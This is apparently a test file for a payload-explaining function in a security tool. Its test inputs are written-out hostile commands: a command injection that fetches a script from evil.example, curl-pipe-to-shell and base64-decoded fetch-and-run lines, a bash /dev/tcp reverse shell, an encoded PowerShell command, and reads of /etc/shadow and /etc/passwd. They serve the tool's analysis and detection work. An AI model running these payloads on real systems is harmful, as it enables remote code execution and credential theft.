import { expect, test } from 'bun:test'
import { explainPayload } from '@/lib/payload'

const texts = (payload: string, isCommand = true) => explainPayload(payload, isCommand).parts.map(part => part.text)

test('explains the commands of an attack', () => {
  expect(texts('127.0.0.1; wget http://evil.example/x.sh -O /tmp/x; chmod +x /tmp/x')).toEqual(['wget', 'http://evil.example/x.sh', 'chmod'])
  expect(texts('$(curl http://evil.example/a|sh)')).toEqual(['curl', 'http://evil.example/a', '|sh'])
  expect(texts('bash -c "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"')).toEqual(['bash', '/dev/tcp/203.0.113.9/4444'])
  expect(texts('/bin/cat /etc/shadow')).toEqual(['cat', '/etc/shadow'])
})

test('tells a path from a command', () => {
  expect(explainPayload('../../etc/passwd', true)).toMatchObject({ hasCommand: false, parts: [{ text: '../../' }, { text: '/etc/passwd' }] })
  expect(texts('find a host in the set', false)).toEqual([])
  expect(texts('set=1&id=2&host=x')).toEqual([])
})

test('decodes scripts', () => {
  expect(explainPayload(`echo ${btoa('curl http://evil.example/x.sh | sh')} | base64 -d | bash`, true).decoded).toBe('curl http://evil.example/x.sh | sh')
  const wide = btoa([...'whoami /all'].map(char => `${char}\0`).join(''))
  expect(explainPayload(`powershell -enc ${wide}`, true).decoded).toBe('whoami /all')
  expect(explainPayload('base64 /var/www/html/index', true).decoded).toBeUndefined()
})
